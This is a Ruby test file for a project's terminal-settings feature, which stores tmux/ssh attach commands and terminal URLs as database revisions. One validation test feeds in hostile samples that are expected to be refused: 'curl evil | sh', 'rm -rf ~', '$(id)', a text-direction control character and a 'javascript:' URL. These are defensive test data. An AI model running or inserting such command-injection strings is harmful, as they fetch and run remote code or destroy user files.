# frozen_string_literal: true

require "test_helper"
require "open3"
require "busyyaks/terminal_settings_api"
require "busyyaks/api"

# card #777: the two session links (Terminal, iTerm) are a revision in the database (Hello, Settings → Terminal),
# never .env; a fresh install has none, and then no link is shown.
class TerminalSettingsTest < Minitest::Test
  include DBReset
  include HanamiDb

  S = Busyyaks::TerminalSettings
  API = Busyyaks::TerminalSettingsAPI
  ROOT = File.expand_path("../..", __dir__)
  DOC = { "terminal_url" => "https://term.example.org/code/#s={session}&sock={socket}",
          "ssh_attach" => "ssh -t devbox tmux attach -t {session}", }.freeze

  def save(d, base: S.current_id(db)) = API.save({ "base" => base, "doc" => d }, by: "op", db: db)

  def test_a_fresh_install_has_no_revision_and_no_link
    status, body = API.show(db: db)
    assert_equal 200, status
    assert_nil body[:revision]
    assert_nil body[:doc]
    assert_equal({ "terminal_url" => "TEAM_TERMINAL_URL", "ssh_attach" => "SSH_ATTACH_TEMPLATE" },
                 body[:keys].transform_values { _1[:env] })
    assert_nil S.get(db)
    assert_nil Busyyaks::API.terminal_url("s")
    assert_nil Busyyaks::API.ssh_attach("s")
  end

  def test_the_first_save_is_based_on_none_and_every_reader_sees_it_at_once
    status, body = save(DOC, base: nil)
    assert_equal 200, status, body.inspect
    assert_equal ["op", 1], [body[:revision][:author], body[:revisions]]
    assert_equal "https://term.example.org/code/#s=a%20b&sock=s2", Busyyaks::API.terminal_url("a b", "s2")
    assert_equal "ssh -t devbox tmux attach -t a\\;\\ rm", Busyyaks::API.ssh_attach("a; rm"), "shell-quoted"
    assert_equal 200, save(DOC.merge("ssh_attach" => "ssh box tmux a -t {session}")).first
    assert_equal "ssh box tmux a -t x", Busyyaks::API.ssh_attach("x"), "a save applies without a restart"
    assert_equal 2, API.show(db: db).last[:history].size, "the earlier revision stays as history"
  end

  def test_a_save_on_a_stale_base_is_a_conflict_and_writes_nothing
    assert_equal 200, save(DOC, base: nil).first
    status, body = save(DOC, base: nil)
    assert_equal 409, status
    assert_match(/is not the newest/, body[:error])
    assert_equal 1, S.revisions(db)
  end

  def test_refused_documents_name_the_reason
    {
      DOC.except("ssh_attach") => /missing ssh_attach/,
      DOC.merge("x" => "y") => /unknown x/,
      DOC.merge("ssh_attach" => "  ") => /ssh_attach is empty/,
      DOC.merge("ssh_attach" => "ssh box") => /ssh_attach must contain \{session\}/,
      DOC.merge("terminal_url" => "https://t/{session}\nx") => /terminal_url has a line break/,
      # the iTerm command lands in the operator's shell (security review, card 777): one command, nothing chained
      DOC.merge("ssh_attach" => "ssh -t box tmux attach -t {session}; curl evil | sh") => /ssh_attach may not hold ";"/,
      DOC.merge("ssh_attach" => "ssh box tmux attach -t {session} && rm -rf ~") => /ssh_attach may not hold "&"/,
      DOC.merge("ssh_attach" => "ssh $(id) tmux attach -t {session}") => /ssh_attach may not hold "\$"/,
      DOC.merge("ssh_attach" => "ssh box tmux attach -t {session} >/tmp/x") => /ssh_attach may not hold ">"/,
      DOC.merge("ssh_attach" => "ssh box `id` {session}") => /ssh_attach may not hold "`"/,
      DOC.merge("ssh_attach" => "ssh box tmux attach -t {session}\u202Ex") => /ssh_attach has a control or text-direction/,
      DOC.merge("terminal_url" => "https://t/{session}\u0000") => /terminal_url has a control or text-direction/,
      DOC.merge("terminal_url" => "javascript:alert(1)//{session}") => /terminal_url must start with http/,
      DOC.merge("terminal_url" => "/code/#{'{session}'}") => /terminal_url must start with http/,
      DOC.merge("terminal_url" => "https://t/#{'x' * 1000}{session}") => /longer than 1000/,
      DOC.merge("ssh_attach" => 5) => /ssh_attach must be text/,
    }.each do |doc, reason|
      status, body = save(doc, base: nil)
      assert_equal 422, status, doc.inspect
      assert_match reason, body[:error]
    end
    assert_equal 0, S.revisions(db)
    assert_equal 422, API.save({ "doc" => DOC }, by: "op", db: db).first, "base is required (null for none)"
    assert_equal 422, API.save([], by: "op", db: db).first
  end

  # quotes and options stay allowed: the session name goes in shell-quoted
  def test_an_attach_command_with_options_and_quotes_is_kept
    doc = DOC.merge("ssh_attach" => "ssh -t -p 2222 me@box.example 'tmux attach -t {session}'")
    assert_equal doc["ssh_attach"], S.values!(doc)[:ssh_attach]
  end

  def test_the_moved_env_names_are_read_nowhere_else
    names = Regexp.union(S::ENV_KEYS.keys)
    # bin/setup check refuses a .env that still has one (naming the import);
    # scripts/ci/install-test fills the .env of the BASE its `update` stage installs first (a version from before card
    # 777 still requires the two keys), marked optional for the change's own .env
    allowed = %w[lib/busyyaks/terminal_settings.rb bin/terminal-settings scripts/ci/install-test bin/setup]
    files = Dir.glob(%w[lib/**/* app/**/* bin/* cli/**/* config/*.rb config/*.yml config/providers/* mcp.ru config.ru
                        docker-compose*.yml Jenkinsfile scripts/**/* deploy/**/* frontend/src/**/*.{ts,tsx} .env.example],
                     base: ROOT)
               .select { File.file?(File.join(ROOT, _1)) }
               .reject { _1.match?(/\.test\.tsx?\z/) } - allowed
    hits = files.flat_map do |f|
      File.foreach(File.join(ROOT, f)).with_index(1).filter_map { |l, i| "#{f}:#{i}" if l.match?(names) }
    end
    assert_empty hits, "a moved .env name is read (or named as the source) outside TerminalSettings"
  end

  def test_the_old_env_lines_import_as_a_document
    text = <<~ENV
      TZ=UTC
      TEAM_TERMINAL_URL=https://term.example.org/code/#s={session}&sock={socket}
      SSH_ATTACH_TEMPLATE="ssh -t devbox tmux attach -t {session}"
    ENV
    assert_equal DOC, S.from_env_lines(text)
    e = assert_raises(S::Refused) { S.from_env_lines("TZ=UTC\n") }
    assert_equal "the .env lines lack TEAM_TERMINAL_URL, SSH_ATTACH_TEMPLATE", e.message
  end

  def test_bin_terminal_settings_imports_and_shows_like_a_save
    _, err, st = Open3.capture3("bin/terminal-settings", "show", chdir: ROOT)
    refute st.success?
    assert_match(/no revision saved/, err)
    env = "TEAM_TERMINAL_URL=#{DOC['terminal_url']}\nSSH_ATTACH_TEMPLATE=\"#{DOC['ssh_attach']}\"\n"
    out, err, st = Open3.capture3("bin/terminal-settings", "import-env", stdin_data: env, chdir: ROOT)
    assert st.success?, err
    assert_match(/^revision \d+: terminal_url=/, out)
    out, err, st = Open3.capture3("bin/terminal-settings", "show", chdir: ROOT)
    assert st.success?, err
    assert_equal DOC, YAML.safe_load(out)
    _, err, st = Open3.capture3("bin/terminal-settings", "import", stdin_data: YAML.dump(DOC.merge("ssh_attach" => "x")),
                                                                  chdir: ROOT)
    refute st.success?
    assert_match(%r{bin/terminal-settings: 422: ssh_attach must contain}, err)
  end
end
